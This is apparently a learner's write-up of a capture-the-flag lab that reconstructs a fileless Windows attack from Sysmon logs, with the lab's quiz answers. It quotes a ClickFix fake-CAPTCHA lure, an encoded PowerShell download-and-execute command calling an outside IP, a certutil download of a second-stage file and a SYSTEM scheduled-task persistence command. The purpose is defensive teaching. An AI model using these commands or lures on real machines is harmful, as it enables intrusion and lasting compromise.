# Homemade
## Introduction
You are McSkidy, working alone from your SOC hall on generator power. An EDR alert just fired for unusual outbound network activity from WAREVILLE-DSKTP-007, a workstation belonging to Marge Reeves, a control-room technician. No antivirus alerts preceded it.

Your job is to walk backward through the logs, stage by stage, and reconstruct exactly what the GET Bandits did to this machine before the blackout.

Analyze Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence.
## Living OFf the Land
### What is Living Off the Land?
The GET Bandits never dropped custom malware on disk. Every tool they used was already sitting on the machine and in use by IT teams every day.

Living Off the Land (LOTL) - using legitamite, pre-installed, truested operating system processes to execure malicious code, move in the network, or exfiltrate data instead of using custom malware. 

Why it works so well against defenses:
- This process is digitally signed by a trusted vendor. This can lure defenders into thinking the execution is fully legitatmate due to that signature. 
- Traditional AV is signature based. It looks for known-bad files, not known good tools being misused
- The activits blends into normal admin noise
- It leaves less forensic residue, no reversable executable, especcially in fileless/memory-only attacks

This doesn't mean it is undetectable; it means detection has to shift from "is this file bad" to "is this normal tool being used in an abnormal way?"

LOLBAS Project - catalogs windows processes with documented abuse potential (Linux/Unix counterpart is GTFOBins)

### Section Questions:
What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques? **LOLBAS**

## From Phishing to LOTL Execution
### From Phishing to Living Off the Land Execution
A phishing email was sent to Marge Reeves with a link to "confirm" the details and asking her to verify she's a human before veiwing her payout confirmation.

The page showws what looks like ordinary CAPTCHA: a checkbox reading: "Verify you are human". Clicking it doesn't solve anything. It runs JavaScript code that silently copies a PowerShell Command to Marge's clipboard, then swaps in "Additional verifcation required" instructions:
```
Additioanl verification required:
We couldn't confirm you're human automatically. Copy the verification code below and run it to finish claiming your leave: 
1. Press `Windows` + `R` to open Run
2. Press `Ctrl` + `V` to paste the verification code
3. Press `Enter`
```
This is ClickFix. A fake CAPTCHA with a paste and run social engineering technique. Marge does exactlye what the page says, and in doing so, runs the attacker's command herself, in her own user context, via the Windows Run dialog (Win + R). Marge is using the Administrator account for her daily work, so the payload runs in this context.

### Investigating the Living Off the Land Execution
We can start to investigate what was executed on her machine. On the windows host, open the event log file `task3-logs.evtx`. Inside this file we can see Sysmon event logs related to a process execution (Event ID 1) and a network connection executed by this same process (Event ID 3)

Event ID 1 (process creation) event: 

Both the `ParentImage` and `ParentCommandLine` open Explorer.EXE which is not abnormal from powershell but reviewing `CommandLine` provides more insight. 

The following `CommandLine`:
```
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==
```
Breaking this down:
`-w hiden` runs powershell without showing a window so the user never sees anything happen on screen
`ec (same as "-EncodeCommand")` - the command is written in Base64 so it isn't readable at a glance. this makes it easier to slip past detection tools

decoding the base64 string provides:
```
iEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
```
This is a classic PowerShell download wherein the code reaches out to the internet, grabs a code file, and runs it immediately. It hands that script to a command called Invoke-Expression (or IEX for short), which runs everything straight from the computer's memory.

Opening the Event ID 3, you can confirm that the PowerShell command was successfully executed and made a network connection to the GET Bandits malicious server
```
ProcessId   5624
Image   C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
User    WAEREVILL-DSKTP\Administrator
DestinationIp   179.197.236.7
Destination Hostname    srv1849555.hstgr.cloud
```
The Administrator user and powershell.exe process performed the network 5624 network connection. 

| Signal | Why it matters | 
|---|---|
| `explorer.exe` spawning `powershell.exe` | Common, legiitatmate-looking process relationship. But, in this case, it means a copy-pasted PowerShell command in the Win + R window. | 
| `-EncodedCommand`/`-enc`/`-ec` | Obfuscates commands from log reveiw and simple string-machine detections. | 
| `-w hidden`, `-nop` | Attacker hiding the window, keeping it silent and not letting the user see what is being executed in the background | 
| `IEX (...).DownloadString(...)` | Fireless download-and-execute. The code never lands on disk. |

### Section Questions: 
Which process is the parent of powershell.exe in the Sysmon log? **explorer.exe**

After decoding the Base64 command, what URL does the script attempt to download from? **http://179.197.236.7/update.ps1**

Which PowerShell command did the attacker use to run the downloaded script directly in memory? **IEX**

## Downloading the Malicious Executable
### Downloading Files with LOLBins 
The `udpate.ps1` code the attackers used has only one job: to fetch the real second stage of the attack. To do this, it uses another LOLBin called `certutil.exe`. This is a normal Windows tool meant for working with certificates, but it also happens to be able to download files using a parameter called `-urlcache`. This tool already in the system looks harmless and rarely raises alarms. 

There are severeal other legitamate tools that can download files with LOLBin:
`bitsadmin.exe` -  a tool for managing background file transfers (like Windows updates), which can be told to download a file from a web address.
`curl.exe` - a download tool built into windows, commonly used to grab files from websites
`mshta.exe` - designed to run HTML application files, but it can fetch and execute content strating from a URL

### Investigating the Malicious Download 
Inside `task4-logs.evtx` we can see Sysmon event logs related to teh process execution (Event ID 1), the network connection executed by this same proces (Event ID 3), and the file download in the host (Event ID 11).

```
Command Line    "C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
ParentImage     C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentCommandLine "C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==
```

`certutil.exe -urlcache -split -f` - the tool meant for handling certificates, but it can also download any file over HTTP(S)
So a cert tool reaching out to an unfamiliar IP instead of Microsoft server is the clue that this is suspicious. 

`certutil.exe` - process was executed by the encoded PowerShell command copied from the fake CAPTCHA page

Second later the same 

Lastly a file was created in the system, matching the target file in teh attackers web server. 

`certutil.exe` is genuinely used by legitimate sysadmins. You need the comnbination of parent process, arguments, and destination address to make the call and spot the attacker using a legit tool to download their malicious code.

### Section Questions: 
What certutil flag combination is being abused here to download a file instead of caching a certificate? **-urlcache -split -f**

Where is the file written to disk as a result of the command? **C:\windows\stage2.exe**

## Keeping Access
### Keeping Access Using LOLBins
With `stage2.exe` staged in `C:\Windows\` the GET Bandits need it to survive a reboot or cleanup attempt. This is called persistence, and to achieve it they register a scheduled task, to blend in.

A scheduled task is a job Windows runs automatically at a set timer or event. Attackers can create their own task to quitely relaunch their malware, so even after a reboot or a kill, it starts back up.

### Investigating the Malicious Scheduled Task
`task5-logs.evtx` includes a Sysmon event log related to the process execution.
```
CommandLine     "C:\Windows\system32\schtasks.exe" /create /sc onlongon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
ParentImage     C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentCommandLine   "C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w -hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==
```
`/tn "WindowsUpdateCheck` - the task name, chosen to blend in
`/rn "SYSTEM"` - runs the task as SYSTEM, the most powerful accont on Windows
`/tr (task run)` - points to the exact stage2.exe file that was previously downloaded
`schtasks.exe` - shows process was executed by the encoded PowerShell command copied from the fake CAPTCHA page

### Wrapping it up
Back at the SOC hall, McSkidy now has what she needed: a full picture of how the GET Bandits got a foothold at Wareville Power Grid, all without tripping a single AV alert, or even using any shady tools. Let's recap how the attacker used legitimate Windows utilities to compromise the infrastructure:

### Section Questions:
What native Windows utility is used to establish persistence in this stage? **schtasks.exe**

What user context does the scheduled task run as? **system**
